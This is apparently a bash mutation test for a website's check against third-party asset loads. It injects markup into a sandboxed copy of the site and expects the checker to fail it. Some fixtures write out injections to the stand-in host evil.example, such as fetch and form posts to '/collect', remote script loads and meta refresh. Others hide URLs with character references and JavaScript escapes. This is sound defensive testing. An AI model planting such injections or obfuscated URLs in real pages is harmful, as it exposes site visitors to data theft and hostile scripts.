#!/usr/bin/env bash
# Tests test-third-party-assets.sh itself: each case below breaks a copy of
# webapp/ in one way the website could regress, and the case passes only when
# the named check reports FAIL. An unbroken copy must pass every check, which
# also proves that links, canonical URLs, metadata and URLs shown as text are
# not mistaken for loads from another origin.
#
# Usage:  webapp/deploy/test-third-party-assets-mutations.sh [path/to/webapp]
# The copy needs every served file, including the ones fetch-vendored.sh
# downloads. With node_modules installed in webapp/deploy, the stylesheet
# rebuild cases run as well.
set -uo pipefail

DEPLOY_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WEBAPP="${1:-$(dirname "$DEPLOY_DIR")}"
WEBAPP="$(cd "$WEBAPP" && pwd)"
TEST="$DEPLOY_DIR/test-third-party-assets.sh"

PASS=0; FAIL=0
SANDBOX="$(mktemp -d)"
trap 'rm -rf "$SANDBOX"' EXIT

fresh_copy() {
    rm -rf "$SANDBOX/webapp"
    rsync -a --exclude node_modules "$WEBAPP/" "$SANDBOX/webapp/"
    if [ -d "$WEBAPP/deploy/node_modules" ]; then
        ln -s "$WEBAPP/deploy/node_modules" "$SANDBOX/webapp/deploy/node_modules"
    fi
}

# Appends the given markup just before </body> of the given page.
inject() { # page markup
    MARKUP="$2" perl -0pi -e 's{</body>}{$ENV{MARKUP}\n</body>}' "$SANDBOX/webapp/$1"
}

STYLESHEET_LINK() {
    printf '<link rel="stylesheet" href="/public/css/%s" />' \
        "$(basename "$(find "$SANDBOX/webapp/public/css" -name 'site.*.css' | head -1)")"
}

new_page() { # name extra-markup [with-stylesheet]
    {
        printf '<!DOCTYPE html>\n<html lang="en">\n<head>\n<meta charset="utf-8" />\n'
        [ "${3:-yes}" = yes ] && STYLESHEET_LINK
        printf '\n</head>\n<body>\n%s\n</body>\n</html>\n' "$2"
    } > "$SANDBOX/webapp/$1"
}

run_test() { bash "$TEST" "$@" "$SANDBOX/webapp" 2>&1; }

expect_result() { # FAIL|ok description check-name mutation [test options]
    local want="$1" description="$2" check="$3" mutation="$4"; shift 4
    fresh_copy
    "$mutation"
    local out
    out="$(run_test "$@")"
    if printf '%s\n' "$out" | grep -qxF "  $(printf '%-4s' "$want") $check"; then
        printf '  ok   %s\n' "$description"; PASS=$((PASS + 1))
    else
        printf '  FAIL %s\n       expected "%s" to report %s; output:\n' "$description" "$check" "$want"
        printf '%s\n' "$out" | sed 's/^/       | /'
        FAIL=$((FAIL + 1))
    fi
}
expect_fail() { expect_result FAIL "$@"; }
# For a property of a broken copy that must still hold, such as deploy.sh
# stopping before it writes anything when a vendored file is missing.
expect_pass() { expect_result ok "$@"; }

ORIGIN="no page, stylesheet or site script loads from another origin"
ROOT="every page loads its assets from the site root"

m_srcset_single()  { inject index.html "<img alt=\"\" srcset='https://evil.example/a.png 2x' />"; }
m_svg_image()      { inject index.html '<svg><image href="https://evil.example/a.png" /></svg>'; }
m_svg_use()        { inject index.html '<svg><use xlink:href="//evil.example/s.svg#i" /></svg>'; }
m_style_single()   { inject index.html "<div style='background:url(https://evil.example/a.png)'></div>"; }
m_script_src_prop(){ inject index.html '<script>var s = document.createElement("script"); s.src = "https://evil.example/a.js";</script>'; }
m_fetch()          { inject docs.html "<script>fetch('https://evil.example/collect');</script>"; }
m_form_action()    { inject privacy.html '<form action="https://evil.example/collect" method="post"></form>'; }
m_css_import()     { printf '@import url("https://evil.example/a.css");\n' >> "$(find "$SANDBOX/webapp/public/css" -name 'site.*.css' | head -1)"; }
m_new_page_remote(){ new_page terms.html '<script src="https://evil.example/a.js"></script>'; }
m_new_page_nocss() { new_page terms.html '<p>Terms</p>' no; }
m_relative_css()   { perl -pi -e 's{href="/public/css/}{href="public/css/}' "$SANDBOX/webapp/index.html"; }
m_relative_js()    { perl -pi -e 's{src="/public/vendor/}{src="public/vendor/}' "$SANDBOX/webapp/index.html"; }
m_missing_vendor() { find "$SANDBOX/webapp/public/vendor" -name '*.js' -print -quit | xargs rm -f; }
m_nginx_no_expires(){ perl -0pi -e 's#(location / \{[^}]*?)\n\s*expires -1;#$1#s' "$SANDBOX/webapp/deploy/nginx.conf"; }
m_nginx_page_header(){ perl -0pi -e 's#(location = /docs \{)#$1\n        add_header Cache-Control "no-cache";#' "$SANDBOX/webapp/deploy/nginx.conf"; }
m_nginx_csp_remote(){ perl -pi -e "s{script-src 'self'}{script-src 'self' https://cdn.example}" "$SANDBOX/webapp/deploy/nginx.conf"; }
m_nginx_no_csp()   { perl -ni -e 'print unless /Content-Security-Policy/' "$SANDBOX/webapp/deploy/nginx.conf"; }
m_unreadable_page(){ new_page 'terms of use.html' '<p>Terms</p>'; }
m_new_page_class() { new_page terms.html '<p class="pt-[13px]">Terms</p>'; }
# A browser decodes character references in an attribute value and escapes
# in a JavaScript string before it uses the URL.
m_charref_numeric(){ inject index.html '<img alt="" src="https:&#47;&#x2F;evil.example/a.png" />'; }
m_charref_named()  { inject index.html '<img alt="" src="https&colon;&sol;&sol;evil&period;example/a.png" />'; }
m_js_escaped_slash(){ inject docs.html '<script>fetch("https:\/\/evil.example/a");</script>'; }
m_js_hex_escape()  { inject docs.html '<script>fetch("https\x3a\u002f\u{2f}evil.example/a");</script>'; }
m_onclick_escaped(){ inject privacy.html "<button onclick=\"fetch('https:\\/\\/evil.example/a')\">x</button>"; }
m_markup_in_js_escaped(){ inject docs.html "<script>document.body.innerHTML = '<img src=\"https:\\/\\/evil.example/a.png\">';</script>"; }
m_meta_refresh()   { perl -pi -e 's{(<meta charset[^>]*>)}{$1\n<meta http-equiv="Refresh" content="0;url=https://evil.example/" />}i' "$SANDBOX/webapp/index.html"; }
m_local_script()   {
    mkdir -p "$SANDBOX/webapp/public/js"
    printf "fetch('https://evil.example/collect');\n" > "$SANDBOX/webapp/public/js/app.js"
    inject index.html '<script src="/public/js/app.js"></script>'
}
# Any failure after deploy.sh has rewritten the pages.
m_deploy_fails_late(){ perl -pi -e 'print "exit 1\n" if /^# .* 3\. Deploy & Validate Nginx/' "$SANDBOX/webapp/deploy/deploy.sh"; }
m_unused_image()   { cp "$SANDBOX/webapp/public/images/favicon.png" "$SANDBOX/webapp/public/images/forgotten.png"; }
m_relative_img()   { perl -pi -e 's{src="/public/images/}{src="public/images/}' "$SANDBOX/webapp/index.html"; }
m_relative_icon()  { perl -pi -e 's{(rel="icon"[^>]*href=")/public/}{$1public/}' "$SANDBOX/webapp/docs.html"; }
m_relative_js_path(){ perl -pi -e "s{openLightbox\\('/public/}{openLightbox('public/}" "$SANDBOX/webapp/index.html"; }

echo "mutating copies of $WEBAPP"

fresh_copy
BASELINE="$(run_test)"
if printf '%s\n' "$BASELINE" | grep -q '^  FAIL '; then
    printf '  FAIL the unmodified copy passes every check\n'
    printf '%s\n' "$BASELINE" | sed 's/^/       | /'
    FAIL=$((FAIL + 1))
else
    printf '  ok   the unmodified copy passes every check\n'; PASS=$((PASS + 1))
fi

expect_fail "single-quoted srcset on another origin"        "$ORIGIN" m_srcset_single
expect_fail "SVG <image href> on another origin"             "$ORIGIN" m_svg_image
expect_fail "SVG <use xlink:href> on another origin"         "$ORIGIN" m_svg_use
expect_fail "single-quoted inline style url()"               "$ORIGIN" m_style_single
expect_fail "script that sets src to another origin"         "$ORIGIN" m_script_src_prop
expect_fail "script that fetches from another origin"        "$ORIGIN" m_fetch
expect_fail "form that posts to another origin"              "$ORIGIN" m_form_action
expect_fail "stylesheet @import from another origin"         "$ORIGIN" m_css_import
expect_fail "new page loading a remote script"               "$ORIGIN" m_new_page_remote
expect_fail "numeric character references in a URL"          "$ORIGIN" m_charref_numeric
expect_fail "named character references in a URL"            "$ORIGIN" m_charref_named
expect_fail "script URL with escaped slashes"                "$ORIGIN" m_js_escaped_slash
expect_fail "script URL with hex and Unicode escapes"        "$ORIGIN" m_js_hex_escape
expect_fail "event handler URL with escaped slashes"         "$ORIGIN" m_onclick_escaped
expect_fail "markup in a script with escaped slashes"        "$ORIGIN" m_markup_in_js_escaped
expect_fail "meta refresh to another origin"                 "$ORIGIN" m_meta_refresh
expect_fail "site script that fetches from another origin"   "$ORIGIN" m_local_script
expect_fail "new page without the compiled stylesheet" \
    "every page links the compiled stylesheet" m_new_page_nocss
expect_fail "stylesheet linked by a relative path"           "$ROOT" m_relative_css
expect_fail "script loaded by a relative path"               "$ROOT" m_relative_js
expect_fail "image loaded by a relative path"                "$ROOT" m_relative_img
expect_fail "icon linked by a relative path"                 "$ROOT" m_relative_icon
expect_fail "image path in a script relative to the page"    "$ROOT" m_relative_js_path
expect_fail "image that nothing on the site uses"             "every image under public/images is used by the site" m_unused_image
expect_fail "vendored script missing" \
    "every recorded third-party file has its recorded sha256" m_missing_vendor
expect_fail "page the URL scanner cannot read" \
    "scan-asset-urls.pl read every page, stylesheet and site script" m_unreadable_page
expect_fail "deploy without the vendored script" \
    "deploy.sh succeeds on a copy of webapp/" m_missing_vendor
expect_pass "deploy without the vendored script rewrites nothing" \
    "a failed deploy.sh leaves webapp/ unchanged" m_missing_vendor
expect_fail "deploy that fails after rewriting the pages" \
    "a failed deploy.sh leaves webapp/ unchanged" m_deploy_fails_late
expect_fail "page served without revalidation" \
    "nginx makes browsers revalidate every page" m_nginx_no_expires
expect_fail "page location with its own add_header" \
    "nginx makes browsers revalidate every page" m_nginx_page_header
expect_fail "Content-Security-Policy allows another origin" \
    "nginx sends a Content-Security-Policy that allows only the site itself" m_nginx_csp_remote
expect_fail "Content-Security-Policy missing" \
    "nginx sends a Content-Security-Policy that allows only the site itself" m_nginx_no_csp
if [ -d "$WEBAPP/deploy/node_modules" ]; then
    expect_fail "new page using a class the stylesheet lacks" \
        "rebuilding from package-lock.json reproduces the committed files" m_new_page_class --rebuild
else
    echo "  skip new page using a class the stylesheet lacks (no node_modules)"
fi

echo
if [ "$FAIL" -eq 0 ]; then echo "all $PASS passed"; else echo "$FAIL failed, $PASS passed"; exit 1; fi
